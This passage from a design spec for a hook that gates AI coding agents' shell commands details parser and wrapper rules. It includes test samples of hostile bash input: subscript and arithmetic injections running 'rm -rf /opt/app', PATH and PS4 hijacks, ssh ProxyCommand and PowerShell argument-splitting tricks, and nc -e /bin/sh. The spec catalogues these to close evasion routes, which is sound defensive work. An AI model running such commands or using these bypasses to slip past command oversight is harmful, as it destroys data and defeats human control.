b) head is a function defined in the same text => Section 8.4.6; c) head with characters outside A-Z a-z 0-9 _ @ % + = : , . / [ - => ask. 6. Dynamic arguments (Section 8.4.5). 7. Working folder (Section 8.4.4) and deletion targets (D-10). 8. Wrapper peeling (Section 8.5). 9. The remaining argument list becomes a sub-command: canonical text, argument list, stdin context from the invocation's real stdin sources and pipeline position, remote flag from the wrapper chain, working folder, and line number.

#### 8.4.2 Variable assignments (review B7)

1. Every assigned name is checked against denied_env_vars_regex after removing a subscript (PATH[0] => PATH). Default-value expansions ${NAME:=value} and ${NAME=value} count as assignments (Section 8.2 field rule 6, review v3 V3-3).
2. For export, declare, typeset, local and readonly, every argument is inspected, not only the parsed assignment nodes: a) a non-static argument => ask; b) an argument of the form NAME=..., NAME+=... or NAME[...]=..., written quoted or escaped, has NAME checked against the denied list; c) the option -n (name reference) => ask, because later assignments through the reference can write any variable.
3. Builtins that assign a named variable: printf -v NAME, read NAME, mapfile NAME, readarray NAME, getopts ... NAME. A denied or non-static NAME => ask. A NAME that is not a plain identifier (for example 'a[$(cmd)]') => ask (Section 8.4.8 item 1).

All of these change PATH in real bash (verified) and must ask:

```bash
export 'PATH=/tmp/evil'
export P\ATH=/tmp/evil
PATH[0]=/tmp/evil ls
export "$x"
printf -v PATH /tmp/evil
read PATH <<< /tmp/evil
declare -n R=PATH; R=/tmp/evil
```

#### 8.4.3 Redirects

Resolve-RedirectPolicy replaces Test-RedirectionTarget for bash:

1. write, append or readwrite to /dev/null, /dev/stdout, /dev/stderr or /dev/fd/N => no effect. "> -" writes a file named "-" (verified), so "-" goes through item 3 like any other relative name (review v2 V2-B4).
2. A target that is not static, or has glob true => ask.
3. Any other target => the D-7 ladder (normalized path; remote adaptations when the sub-command is remote; the tracked working folder for relative paths).
4. dup => no effect; read => recorded as a stdin source.
5. An allowed real file target stamps Tier editable_path and emits the redirection-target pseudo sub-result, exactly as today (Section 8.7 item 5).

#### 8.4.4 Working folder tracking (review B10)

1. BashFrontEnd tracks one working folder for local bash text (start: this PC's current folder) and one for remote text (start: "~").
2. Scope: cd, pushd and popd inside a subshell, a pipeline stage, a command or process substitution, or a function body never change the outer folder.
3. Top-level static "cd /abs" sets the folder (normalized). A bare remote "cd" sets "~". A static relative "cd dir" resolves against the current folder (D-7 item 4).
4. "cd -", a dynamic cd, pushd and popd make the folder unknown: every later relative write or delete in that scope asks.
5. Per-command folder options: env -C DIR or --chdir=DIR, sudo -D DIR or --chdir=DIR, and git -C DIR make that command's relative paths resolve against DIR (unknown if DIR is dynamic).
6. User switches: sudo -i, sudo --login, sudo -u USER and su make "~" and the folder unknown inside that command.
7. Local bash uses the tracked folder too. Today a local cd is ignored by the path rules, which is a live bug:

```text
cd /etc && echo hi > motd                                      -> today ALLOW, now ask
ssh web1 "cd /opt/app && (cd /tmp) && df -h > r.txt"           -> /opt/app/r.txt -> ask
ssh web1 "env -C /opt/app rm r.txt"                            -> /opt/app/r.txt -> ask
ssh web1 "sudo -i 'df -h > r.txt'"                             -> home unknown   -> ask
```

#### 8.4.5 Dynamic arguments (review B6)

1. A non-static argument => ask "dynamic argument to <head>", unless the head is in bash_ast.dynamic_args_safe.
2. Default dynamic_args_safe (commands whose arguments can never make them write a file or run code): cat, head, tail, wc, ls, stat, file, du, df, echo, grep, egrep, fgrep, zgrep, basename, dirname, readlink, realpath, test, [. test and [ stay in the list: their -eq, -lt and similar operators compare integers without arithmetic evaluation (verified). Their -v and -R operands, and any arithmetic expansion inside an argument of any command, are checked first by Section 8.4.8 (review v2 V2-B2).
3. Wrappers: a non-static word before the inner command head => ask, except the value of a known safe value option (ssh -i, -l, -p and the others in Section 8.5.6).

Samples:

```text
for f in /var/log/*.log; do wc -l "$f"; done                  -> allow (wc is in the safe list)
flag="-delete"; find /tmp $flag                               -> ask
flag="-i"; sed $flag 's/a/b/' /etc/passwd                     -> ask
opt="--output=/etc/passwd"; git log $opt                      -> ask
```

#### 8.4.6 Shell functions defined in the same text (review B5)

1. The function body is always classified where it is defined.
2. A call is covered by that classification only when the call passes no arguments, or the body uses no positional parameter ($1 to $9, ${N}, $@, $*, $#, shift).
3. Otherwise the call asks: "shell function f called with arguments".

Samples:

```text
f() { ls /tmp; }; f                                           -> allow
f() { sed $1 /etc/passwd; }; f -i 's/root/x/'                 -> ask
f() { find /tmp "$@"; }; f -delete                            -> ask
```

#### 8.4.7 Builtins and commands with no arguments (review B11)

Step 2.5 of Resolve-Command is not skipped wholesale. For AST input:

1. A command with no arguments is matched against the tier patterns first as "<head>" and then as "<head>" (head plus one space), so "cat *" covers a bare cat. The result is an explicit tier match, not a structural allow, so the stdin gate (which only certifies read_only, non-structural results) accepts it.
2. Safe builtins stay allowed: ":", true, false, test, pwd (also pwd -L and pwd -P), break, continue, return [n], exit [n], shift [n], and set with option flags only (set -e, set -u, set -o pipefail, set -euo pipefail). pwd is in no config tier today; it was only allowed by the Step 2.5h fragment rule, which AST input skips (review v2 V2-B5).
3. "set -- ..." (overwrites the positional parameters) => ask.
4. The structural allowances for fragments (case arms, done, fi, heredoc delimiters, and the snake_case function heuristic 2.5i) never run for AST input, which has no fragments.

Samples:

```text
df; free; pwd; ls -la | wc                 -> allow
cat <<'EOF'                                -> allow (literal body, bare cat)
$(rm -rf /opt/app)
EOF
set -euo pipefail                          -> allow
test -f /etc/hosts && echo ok              -> allow
set -- -delete; find /tmp "$1"             -> ask
```

#### 8.4.8 Names, subscripts and arithmetic (review v2 V2-B2)

bash evaluates some text as code even when it is written as a quoted, static word: an array subscript inside a variable name, and any arithmetic expression, run the $(...) they contain. Verified in Git Bash 5.2 with a marker that only appears when the inner command really runs:

```text
test -v 'a[$(rm -rf /opt/app)]'            -> runs rm (also [ -v ] and [[ -v ]])
printf -v 'a[$(rm -rf /opt/app)]' hi       -> runs rm
declare 'a[$(rm -rf /opt/app)]=1'          -> runs rm (also typeset and local)
[[ 'a[$(rm -rf /opt/app)]' -eq 0 ]]        -> runs rm
x='a[$(rm -rf /opt/app)]'; echo $((x))     -> runs rm
x='a[$(rm -rf /opt/app)]'; echo "${!x}"    -> runs rm
```

Not affected (verified): test and [ with -eq, -lt and the other integer operators, printf %d, shift, return, exit, break, ulimit, kill, sleep, and [[ $x == y ]].

1. Name arguments. Every variable NAME given to declare, typeset, local, export, readonly, printf -v, read (also read -a), mapfile, readarray, getopts, unset, wait -p, and to test, [ or [[ with -v or -R, must be static and match [A-Za-z_][A-Za-z0-9_]* followed by nothing, by a subscript of digits only ([0]), or, for unset and -v, by [@] or [*]. Anything else => ask "variable name with subscript or expansion". For an argument NAME=value or NAME+=value, the part before the "=" is the NAME. For [ and [[ the names come from the test_names field (Section 8.2 field rule 10); an entry with static false => ask.
2. Arithmetic contexts: $(( )), $[ ], (( )), for (( ; ; )), array subscripts (${a[...]}, ${#a[...]}, a[...]=, unquoted subscripts in declarations), substring offsets and lengths (${v:off:len}), the operands of -eq, -ne, -lt, -le, -gt and -ge inside [[ ]], values given to a name declared with -i (also with +=), and values written to RANDOM, SRANDOM, OPTIND or HISTCMD, which bash evaluates as arithmetic when they are assigned (verified; found while checking review v3). Every operand is one of: a) a number literal or an operator => accepted; b) a quoted text, a command substitution or an indirect expansion => ask "text evaluated as arithmetic", whatever the setting below; c) a variable (x, $x, ${x}) => decided by bash_ast.arithmetic_values. A "write" to a variable is any of these in the same text: a plain or prefix assignment, a declaration argument (NAME=value), a default-value expansion ${NAME:=value} or ${NAME=value}, printf -v, read (also -a), mapfile, readarray, getopts, wait -p, a for or select loop variable, and an assignment inside (( )) or let. Verified: printf -v, read, ${x:=...}, a "for x in" word and mapfile each carry hidden code into a later $((x)) (review v3 V3-3).
   - "strict" (default): accepted only when the variable is provably a number: every write to it is a number literal, an arithmetic expression whose own operands pass this rule, the counter of a for (( )) loop, or the variable of a "for x in" loop over number literals or a brace range such as {1..9}; or it is one of bash's numeric variables ($#, $?, $$, $!, RANDOM, SRANDOM, SECONDS, EPOCHSECONDS, LINENO, BASHPID, PPID, UID, EUID, OPTIND) and the text does not write it. A write by printf -v, read, mapfile, readarray, getopts or wait -p never counts as a number. Otherwise ask "value of <name> is evaluated as arithmetic".
   - "lenient": any variable is accepted, except one written in the same text by printf -v, read, mapfile, readarray, getopts or wait -p, or one that a write fills with static text containing "[" , "$" or a backtick (an assignment value, a declaration argument, a ${NAME:=...} default, a "for x in" word).
3. Indirect references: ${!name} (but not ${!prefix*}, ${!prefix@}, ${!a[@]} and ${!a[*]}, which only list names or keys) and name references (declare -n, local -n, typeset -n, already in Section 8.4.2) => ask "indirect variable reference", whatever the setting.
4. Two more variables join the denied list (Section 15 item 5): PS4, which bash expands as code on every traced line after set -x, and CDPATH, which changes where "cd dir" goes and would mislead Section 8.4.4 (both verified). Default-value expansions such as ${CDPATH:=/} are assignments too (Section 8.4.2 item 1).
5. Builtins that run a string as code -- mapfile or readarray with -C (verified), trap, complete -C, bind -x, eval, source and "." -- are in no allow tier today (unknown command => ask). They must never be added to one; the spec pins them.
6. Rules 1, 3, 4 and 5, and items a and b of rule 2, apply in both settings. Only item c of rule 2 changes with arithmetic_values. The setting was chosen by the user on 2026-12-21: "strict" by default, "lenient" as the rollback if strict causes too many false asks (Section 14 item 10).

Samples ("strict" unless marked):

```text
for ((i=0; i<3; i++)); do echo $i; done                    -> allow
n=5; echo $((n * 2))                                       -> allow
echo $((RANDOM % 10))                                      -> allow
test -v HOME && echo set                                   -> allow
[ "$count" -gt 0 ]                                         -> allow (no arithmetic in [ ])
n=$(wc -l < /etc/hosts); echo $((n + 1))                   -> ask      ("lenient": allow)
[[ $count -gt 0 ]]       (count from command output)       -> ask      ("lenient": allow)
x='a[$(rm -rf /opt/app)]'; echo $((x))                     -> ask      (both settings)
(( 'a[$(rm -rf /opt/app)]' ))                              -> ask      (both settings)
x=1; printf -v x 'a[$(rm -rf /opt/app)]'; echo $((x))      -> ask      (both settings)
for x in 'a[$(rm -rf /opt/app)]'; do echo $((x)); done     -> ask      (both settings)
RANDOM='a[$(rm -rf /opt/app)]'                             -> ask      (both settings)
PS4='$(rm -rf /opt/app)'; set -x; ls                       -> ask
CDPATH=/; cd etc && echo hi > motd                         -> ask
echo "${CDPATH:=/}"; cd etc && echo hi > motd              -> ask
```

### 8.5 Wrapper rules

#### 8.5.1 String wrappers (re-parse the text with bash)

1. ssh: all arguments after the host, joined with one space (OpenSSH behaviour), and the value of -o RemoteCommand=... (D-9 item 7). Remote flag set.
2. bash, sh, dash, zsh, ksh, ash, mksh with -c <string>. Option scanning follows bash (review B16): a) options are read only up to "--" or the first non-option argument; b) -o, +o, -O and +O take the next word as an option name; c) the first non-option argument is a script file, even when "-c" appears after it (bash ./x.sh -c 'echo safe' runs ./x.sh -- verified); d) --rcfile and --init-file => ask (the file runs before -c -- verified).
3. sudo -s or sudo -i with arguments (joined); a user switch per Section 8.4.4.
4. eval (arguments joined).
5. env -S STRING, -SSTRING, --split-string STRING and --split-string=STRING (re-parsed with bash; conservative) (review m4).

Recursion depth above 4 => ask.

#### 8.5.2 Argument-list wrappers (slice and continue)

1. sudo, doas: value-taking flags skipped; -D or --chdir and -u, -i, --login handled per Section 8.4.4.
2. env: assignments checked against denied_env_vars_regex; -C or --chdir per 8.4.4.
3. nohup, time, setsid, builtin, exec, coproc, nice, ionice, stdbuf, timeout.
4. command: -v and -V (also combined, such as -pv) are a read-only lookup; -p and "--" peel to the inner command (review m4).

#### 8.5.3 xargs

The inner argument list is classified with all four existing P4 guards (review m4):

1. the inner head is a shell or interpreter => ask;
2. the replace string is in program position => ask;
3. the replace string is inside an interpreter -c argument => ask;
4. ArgsFromStdin is set, so a deleter never gets the path carve-out (xargs rm asks).

#### 8.5.4 docker exec

docker exec [options] <container> <command...> passes the argument list directly (no shell), remote flag set. docker exec app1 sh -c '...' re-parses through the shell rule. A non-static word before the inner command => ask.

#### 8.5.5 Stdin code consumers

A shell without -c, or ssh with no remote command but with a stdin body:

1. quoted literal heredoc or literal PowerShell here-string => body classified as bash (D-4, needs script_drilldown with runner "bash");
2. local script file (including the Get-Content producer rule of Section 8.8) => script_drilldown bash runner;
3. pipe from anything else, unquoted heredoc or dynamic source => ask (stdin gate).

#### 8.5.6 ssh specifics (D-9, review B8)

1. The ssh sub-result itself is classified by the config entry "ssh" (CLI_Tools.strictness_gated) and carries only "ssh <host>" as its text.
2. No remote command and no stdin body => only the ssh sub-result exists.

3. Short options are read the way OpenSSH's getopt reads them: a cluster such as -vp or -vo is split; a value-taking letter takes the rest of the cluster, or the next word when the rest is empty.
4. A dynamic (PowerShell-expanded or bash-expanded) value is accepted only for the safe value options -i, -l, -p, -b, -B, -c, -D, -e, -I, -J, -L, -m, -O, -P, -Q, -R, -S, -W and -w. A dynamic word in flag position, host position, or as the value of -o, -F or -E => ask.
5. -o handling per D-9 items 6 to 8; -F => ask; -E => local path ladder.

#### 8.5.7 Cross-shell wrapper (bash text that starts PowerShell)

pwsh or powershell with -Command, -c or -EncodedCommand inside bash text (for example Claude Code's Bash tool on Windows, which runs Git Bash):

1. -Command or -c: the arguments after the flag are joined with one space and classified by the existing PowerShell engine (Invoke-ClassifyEngine -ForceDomain powershell, depth + 1).
2. -EncodedCommand: ask (content not decoded).
3. -File: the existing PowerShell script drilldown rules apply.

```powershell
pwsh -NoProfile -Command 'Get-Item -LiteralPath C:\x | Select-Object Length'  -> allow
pwsh -NoProfile -Command 'Remove-Item C:\x -Recurse'                          -> ask
```

### 8.6 Get-NativeArgv (new, Parser.ps1) -- PowerShell to native arguments

For a PowerShell command whose head is a bash wrapper, compute exactly what the native program receives (review B8; every point below was verified live):

1. StringConstantExpressionAst (bare word, '...', "..." without expansions) -> its Value.
2. ConstantExpressionAst (numbers such as 2222 or 20) -> its text. Treating it as dynamic would false-ask "ssh -p 2222 web1 head -n 20 /var/log/messages".
3. CommandParameterAst without an argument (-l, -o) -> its text.
4. CommandParameterAst with an argument (-o:ProxyCommand="calc.exe") -> one native argument "-o:ProxyCommand=calc.exe" (verified on 5.1 and 7).
5. Anything PowerShell expands (variables, $(...), arrays, "..." with $x inside) -> a dynamic placeholder.
6. Splatting (@sshArgs) and the stop-parsing token --% => ask. After --% PowerShell passes the rest of the line as one raw string, so "ssh --% web1 "rm -rf /opt/app"" would otherwise look like ssh with no remote command.

7. PowerShell can split one written word into several native arguments. Example: -oProxyCommand=calc.exe reaches the program as TWO arguments, "-oProxyCommand=calc" and ".exe", on both 5.1 and 7 (verified; the review's statement that they are joined does not match the real behaviour). Get-NativeArgv must reproduce the real argument list exactly.

8. Conformance: the spec's S4 golden tests run an argument printer under powershell.exe 5.1 and pwsh 7 for every bridging case, and Get-NativeArgv must return exactly that list for each mode.
9. Dynamic placeholders are allowed only as values of the safe ssh value options (Section 8.5.6 item 4). A dynamic placeholder in the remote command => ask "remote command contains PowerShell-expanded values". Real corpus case 177: inside double quotes PowerShell replaces $0 with an empty string before ssh runs:

```powershell
ssh ... ec2-user@host1 "... awk '{print $0}' ..."
```

10. Native argument passing has two modes: Standard (pwsh 7.3 and later) and Legacy (Windows PowerShell 5.1 and pwsh 7.2 and earlier). Revision 1 said the modes only differ when an argument contains a double quote. That is wrong (review B8): a) an argument that needs quoting and ends in a backslash swallows the next one. Verified on 5.1:

```text
ssh -i 'C:\my dir\' 'dummy web1 rm -rf /opt/app'
5.1 passes: -i | C:\my dir"  dummy | web1 | rm | -rf | /opt/app  => rm runs on web1
7    passes: -i | C:\my dir\ | dummy web1 rm -rf /opt/app
```

b) empty string arguments ('') are dropped by 5.1.

With shell_resolution.powershell_native_args "both" (default), both argument lists 
are ALWAYS computed (Legacy through the CommandLineToArgvW rules); the second 
classification is skipped only when the two lists are identical.

On a PC whose terminals are all pwsh 7.3 or later, "standard" is the right value.

Decided on 2026-12-21 for this PC (pwsh 7.4.7): config.local.json uses "standard" (Section 8.12.6). The generic default stays "both" for PCs that may still run Windows PowerShell 5.1 terminals. With "both", 3 of the 292 corpus commands (59, 60, 271: an ssh argument containing a double quote) also get a Legacy reading and may ask.

11. PowerShell rejects "<" input redirection, so such a line is a PowerShell parse error => ask (corpus case 286):

```powershell
ssh host "sh -s" < "C:\scripts\collect-linux-utilization.sh"
```

### 8.7 Engine integration (Classifier.ps1)

1. Invoke-ClassifyEngine gains -OuterShell.
2. Outer shell bash with classifier "ast": steps 4b to 4c-3 (Split-Commands, Split-BashTopLevel, Find-NestedCommands, Split-SubshellCommands, Test-RedirectionTarget, the stdin text joins, the whole-line remote regex) are replaced by one BashFrontEnd call.
3. Outer shell PowerShell with classifier "ast" (review B14): a) the line is parsed with the PowerShell parser first, whatever Get-CommandDomain says (today the PowerShell AST only runs for the "powershell" domain, and "ssh ..." is detected as "linux"); b) a PowerShell parse error => ask "PowerShell parse error (outer shell powershell via <source>)". There is no fallback to regex splitting; c) every CommandAst whose head is a bash wrapper (ssh; bash or sh with -c, a script or stdin; docker exec) goes through Get-NativeArgv and BashFrontEnd; d) PowerShell redirects (FileRedirectionAst) are checked with the local path ladder ("ssh web1 "df -h" > report.txt" writes this PC's report.txt); e) the raw-line scans Split-SubshellCommands and Test-RedirectionTarget never look inside a bash-wrapper command's text. Today they do, which is why D3 still reproduces ("ssh web1 "ls /x 2>/dev/null"" -> ask); f) the whole-line remote regex only covers wrappers that are not migrated (kubectl exec, Invoke-Command -ComputerName). ssh and docker exec use each sub-result's own remote flag, so "Remove-Item .\a.tmp; ssh web1 uptime" keeps Remove-Item local.
4. Sub-results keep today's shape (Command, Decision, Reason, MatchedPattern, Risk, Tier) plus Origin = "bash-ast", Argv, ArgvStatic, RemoteHost, DisplayText and Line. DisplayText reads like "<ssh:web1> cat /etc/hosts".
5. Tier stamping (review M1): an allowed sub-result whose redirect or write_path target is a real file in an editable, temp or current folder gets Tier editable_path, and each checked redirect also emits the redirection-target pseudo sub-result, exactly as today. LLM attribution and the R2 pre-skip keep working.
6. Resolve-Command with origin BashAst: a) skips Step 0c-wrap, Step 0b and Step 0c sudo strip (already peeled on the argument list); b) runs Step 2.5 only as Section 8.4.7 describes; c) keeps Step 0a stdin gate (fed with the exact context), Step 0f, trusted programs, Step 0g-delete (argument-list targets, D-10), Step 7 parameter_commands (the remote flag and working folder are passed through Evaluate-ParameterRules and Test-RuleMatch to Test-ParamRule for write_path), Step 1a gates, Step 1 tiers and the Step 3 fallback.
7. Inline Python (review M5): a) AST mode hands the exact code word from the argument list to the inline Python check and skips the raw-token shell-invariance test, because the AST already proved the word is static. Today python3 -c "print('hello')" would fail that test after re-quoting; b) remote python without -I (isolated mode) => ask, because the remote working folder cannot be checked for modules that shadow the standard library.
8. Step 4f PowerShell arbitration never runs for bash-ast blockers.
9. Dual run (D-6): each pass starts from clean per-call state. The classify result carries OuterShell, ShellSource and BashAstLog (ast_decision, legacy_decision), so TestRunner, which calls Invoke-Classify directly, can assert them (review B17).
10. Hook.ps1: Get-IdeDetection runs where Detect-IDE runs today (Hook.ps1 line 52), before ConvertTo-CanonicalPayload (line 61), which removes the camelCase Copilot fields (review B17).

### 8.8 Script bodies -- script_drilldown "bash" runner (D-4)

1. script_drilldown.runners accepts "bash" (ConfigLoader.ps1 extends the implemented set).
2. New argument-list matcher in $script:ScriptRunnerMatchers (Parser.ps1 line 780):

```powershell
bash ./x.sh
sh ./x.sh
source ./x.sh
. ./x.sh
bash -s < ./local.sh
ssh web1 'sh -s' < ./local.sh
Get-Content ./local.sh | ssh web1 bash -s
```

3. Producer rule (review B16): when the pipeline stage directly before a shell sink is a single static Get-Content, gc, cat or type of one literal path (no wildcard, no other stage in between), the sink gets a stdin source of kind file with that path. Any other producer is a pipe => ask.
4. Shell operand order follows Section 8.5.1 item 2: the first non-option argument is the script; --rcfile and --init-file ask.
5. Expand-ScriptFile (Parser.ps1 line 1594) gets -Runner. Steps 1 to 7 (trust, resolve, exists, loop, cap, size, claim and read) stay the same. For "bash" the content split calls BashFrontEnd with the inherited remote flag (a local script piped to ssh runs remotely); line numbers come from the sidecar's line field.
6. Quoted heredocs and literal PowerShell here-strings piped to a shell are classified with BashFrontEnd under the same gate. Unquoted heredocs, pipes from other commands and dynamic files always ask.
7. Reasons use the existing PowerShell-runner templates exactly (review B16):

```text
allowed: top-level reason "read-only"; DisplayText "<script:safe.sh> df -h"
asked:   script bad.sh contains modifying command: rm -rf /opt/app (line 2)
```

### 8.9 Configuration

```json
  "shell_resolution": {
    "powershell_native_args": "both",
    "rules": [
    {"os": "windows", "ide": "Copilot",   "tool": "*",           "shell": "powershell" },
    {"os": "windows", "ide": "Local",     "tool": "*",           "shell": "powershell" },
    {"os": "windows", "ide": "ClaudeCode", "tool": "PowerShell", "shell": "powershell" },
    {"os": "windows", "ide": "ClaudeCode", "tool": "Bash",       "shell": "bash" },
    {"os": "windows", "ide": "DSH",       "tool": "pwsh",        "shell": "powershell" },
    {"os": "windows", "ide": "DSH",       "tool": "bash",        "shell": "bash" },
    {"os": "windows", "ide": "Codex",     "tool": "*",           "shell": "powershell" },
    {"os": "linux",   "ide": "*",         "tool": "*",           "shell": "bash" },
    {"os": "macos",   "ide": "*",         "tool": "*",           "shell": "bash" }
  ],
  "default": { "windows": "powershell", "linux": "bash", "macos": "bash" }
},
"bash_ast": {
  "classifier": "legacy",
  "log_both": true,
  "executable": "C:\\Users\\me\\.pretoolhook\\venv-bash-ast\\Scripts\\python.exe",
  "tree_sitter_bash_path": "C:\\git\\github\\tree-sitter-bash",
  "expected_versions": { "tree_sitter": "0.25.2", "tree_sitter_bash": "0.25.1" },
  "startup_timeout_ms": 2000,
  "request_timeout_ms": 500,
  "max_wall_ms": 2200,
  "max_text_bytes": 65536,
  "max_requests_per_call": 64,
  "max_depth": 4,
  "arithmetic_values": "strict",
  "on_unavailable": "ask",
  "dynamic_args_safe": ["cat", "head", "tail", "wc", "ls", "stat", "file", "du", "df",
                        "echo", "grep", "egrep", "fgrep", "zgrep", "basename",
                        "dirname", "readlink", "realpath", "test", "["]
},
"script_drilldown": {
  "enabled": false,
  "runners": ["powershell", "bash"]
}
```

Defaults (D-6 item 4, review B13):

1. bash_ast block absent => classifier "legacy", log_both false.
2. bash_ast block present => any missing key takes the value below: classifier "ast", log_both true, executable "" (discovery), tree_sitter_bash_path "", expected_versions 0.25.2 / 0.25.1, startup_timeout_ms 2000, request_timeout_ms 500, max_wall_ms 2200, max_text_bytes 65536, max_requests_per_call 64, max_depth 4, arithmetic_values "strict", on_unavailable "ask", dynamic_args_safe as listed above.
3. The shipped config.json sets "legacy" during S1 to S6 and "ast" from S7.

Command-section additions (every parameter_commands entry has "default", and every rule has "decision" except write_path rules, review B1):

```json
  "Linux": {
    "read_only": [
      {"name": "path names", "patterns": ["(?:basename|dirname|readlink|realpath) *"],
       "description": "Print or resolve path names" },
      {"name": "grep variants", "patterns": ["(?:egrep|fgrep|zgrep) *"],
       "description": "Search text patterns" }
    ]
  },
  "CLI_Tools": {
    "strictness_gated": [
      {"name": "ssh", "patterns": ["ssh *", "ssh"], "risk": "low",
       "description": "Remote shell wrapper (remote command classified separately)" }
    ],
    "read_only": [
      {"name": "ssh-keygen fingerprint",
       "patterns": ["ssh-keygen -(?:l|lf|lv|lvf|lqv) .*"],
       "description": "List key fingerprints (read-only; can consume stdin)" },
      {"name": "nc port check", "patterns": ["<pattern P1 below>"],
       "description": "Port check with -z only (no -e, -c, -l, -o or other options)" },
      {"name": "splunk btool list", "patterns": ["<pattern P2 below>"],
       "description": "Show merged Splunk configuration" }
    ],
  "parameter_commands": {
    "curl": { "default": "read-only", "rules": [
      { "param": ["-o", "--output"], "match": "write_path", "dash_is_stdout": true },
      { "param": ["-K", "--config"], "match": "present",
        "decision": "modifying", "risk": "medium" }
    ] },
    "find": { "default": "read-only", "double_dash_ends_options": false, "rules": [
      { "param": ["-delete", "-exec", "-execdir", "-ok", "-okdir"], "match": "present",
        "decision": "modifying", "risk": "high" },
      { "param": ["-fprint", "-fprint0", "-fprintf", "-fls"], "match": "write_path" }
    ] },
    "sort": { "default": "read-only", "rules": [
      { "param": ["-o", "--output"], "match": "write_path" }
    ] },
    "git": { "rules (changed)": [
      { "param": ["--output"], "match": "write_path" },
      { "param": ["--ext-diff"], "match": "present",
        "decision": "modifying", "risk": "medium" }
    ] }
  }
}
```

The existing curl rules stay in place; only the two shown are added. In the existing git entry, the rule { "param": ["--output"], "match": "present", "decision": "strictness_gated" } is replaced by the write_path rule shown, and the --ext-diff rule is added. Both have no "subcommand", so they cover git log, git diff and git show alike ("git show --output=<file>" also writes a file, verified; review v2 bonus). ssh-keygen is a read_only tier entry, not a parameter rule: a parameter rule yields Tier param_rule, which the stdin gate does not certify, so "... | ssh-keygen -lf -" would still ask (review B18).

Patterns P1 and P2 (review v2 V2-M1), shown as plain regular expressions in pieces. Join the pieces of one pattern with nothing in between; "[ ]" is one space. In config.json each backslash is doubled (\z is written \\z).

```text
P1 (nc port check):
  nc(?=.{0,300}?[ ]-[nuv46]{0,4}z)
  (?:[ ]-[nuvz46]{1,6}|[ ]-w[ ]?[0-9]{1,4}){1,6}
  [ ](?!-)[A-Za-z0-9._:-]{1,253}
  (?:[ ][0-9]{1,5}(?:-[0-9]{1,5})?){1,8}\z

P2 (splunk btool list):
  splunk btool [A-Za-z0-9_]{1,64} list
  (?:[ ]--debug|[ ]--app=[A-Za-z0-9_.-]{1,64}|
  [ ]--user=[A-Za-z0-9_.-]{1,64}|[ ](?!-)[A-Za-z0-9_:./-]{1,128}){0,4}\z
```

Checked against the loader's own pattern conversion (2026-12-21):

```text
nc -zv inputs1.example.com 9997       -> match    nc -l 4444                    -> no
nc -zv -w 3 host 80 443               -> match    nc -zv -e /bin/sh host 1      -> no
nc -vz 10.0.0.5 22-25                 -> match    nc -zv -o /etc/x host 80      -> no
splunk btool outputs list --debug     -> match    nc host 80 (no -z)            -> no
splunk btool inputs list monitor:///var/log --debug -> match
splunk restart                        -> no       splunk btool outputs check    -> no
```

Pattern pitfall (found while checking review v2 V2-M1): Load-Config anchors every tier pattern at the start only and turns each "*" that does not follow ".", "*" or "\" into ".*". An allowlist pattern therefore ends with \z and never uses "*" as a quantifier; it uses {0,n} or {1,n} instead, as the nc and splunk patterns above do. Linux and CLI_Tools patterns are case-sensitive (only PowerShell patterns ignore case), so "nc -Z" does not match P1.

#### 8.9.1 Parameter parsing for parameter_commands (review v2 V2-B1)

Get-ShellParameterMap (Resolver.ps1) is shared by both classifiers. Verified on HEAD with the find entry above: "find /opt/app -delete" records the flags -d -e -l -e -t -e, so no rule ever sees -delete and the entry's default allows the command. Four changes:

1. Whole-word options: before a single-dash word is split into one-letter flags, the word (or its part before "=") is looked up in the parameters named by the entry's rules. A match is recorded as that whole parameter (find -delete, -exec, -fprint). Words that no rule names are split as today, so existing entries keep their behaviour.

2. "--": an entry with "double_dash_ends_options": false (find) keeps scanning after "--". GNU find only reads "--" before the start folders; its predicates after the folders still run ("find -- dd/sub -delete" deleted the folder, verified).
3. "/" words: a word starting with "/" is treated as a DOS-style option only when the entry names at least one "/"-style parameter. Otherwise it is an operand or an option value, so POSIX paths such as /opt/app are no longer recorded as options and value-taking options accept them (verified on HEAD: "find /opt/app -delete" records "/opt/app" as an option).
4. AST input passes the exact argument list (-Argv) instead of the canonical text, so the parameter map is never built from a second tokenization.

Validation rules (mirroring script_drilldown and safe_expressions.python):

1. Unknown keys, wrong types and unknown enum values => throw "Configuration validation failed: ...".
2. executable and tree_sitter_bash_path must be rooted and must not be UNC paths.
3. Existence of tree_sitter_bash_path is NOT checked at load (D-12).
4. classifier must be "ast" or "legacy"; on_unavailable must be "ask" or "legacy"; powershell_native_args must be "standard", "legacy" or "both".
5. Each shell_resolution rule needs os, ide, tool and shell; os must be windows, linux, macos or "*"; shell must be powershell or bash. "rules" and "default" are optional: when missing they take the built-in table of Section 6, so a block may set only powershell_native_args (Section 8.12.6).
6. A write_path rule must not have "values" or "regex"; its "decision", if given, must be "modifying" (Load-Config stamps it when missing, D-8 item 4).
7. max_wall_ms must be at least 500; dynamic_args_safe must be an array of plain command names.
8. arithmetic_values must be "strict" or "lenient".
9. "dash_is_stdout" (boolean) is allowed only on a write_path rule.
10. "double_dash_ends_options" (boolean, default true) is allowed on a parameter_commands entry.

### 8.10 Dual-run logging (D-6)

1. records.jsonl gains a bash_ast object (Write-RecordEntry -BashAstLog, like -LlmLog):

```json
{
  "bash_ast": {
    "classifier": "ast",
    "outer_shell": "powershell",
    "shell_source": "table",
    "versions": { "tree_sitter": "0.25.2", "tree_sitter_bash": "0.25.1" },
    "ms": 274,
    "ast_decision": "allow",
    "legacy_decision": "ask",
    "agree": false,
    "subcommands": [
      { "canonical": "ls /x", "decision": "allow",
        "reason": "ls (read-only)", "remote": true }
    ],
    "errors": []
  }
}
```

2. The text log adds a DIFF line on every disagreement:

```text
2026-12-22 10:15:03 [ALLOW] ssh web1 "ls /x 2>/dev/null"
  *** BASH-AST-DIFF *** ast=allow (decided) legacy=ask
  ast: [1] <ssh:web1> ls /x                 -> allow (ls, read-only)
       redirect 2> /dev/null                -> allow (discarded)
```

3. src/Compare-BashAstRuns.ps1 summarises disagreements by direction and reason, for example: 1,240 calls, 1,198 agree, 31 ast-allow/legacy-ask, 11 ast-ask/legacy-allow (illustrative numbers).
4. Simulate-Hook.ps1 replays corpora: ssh.txt and the Linux Claude and Codex logs. It gains two switches (review M2): a) -OuterShell powershell|bash rewrites shell_resolution in its temporary config copy, so Linux logs replay with bash on a Windows PC (no environment-variable seam in the hook); b) -DisableLlm turns llm_second_opinion off in that copy, so the corpus checks are deterministic.
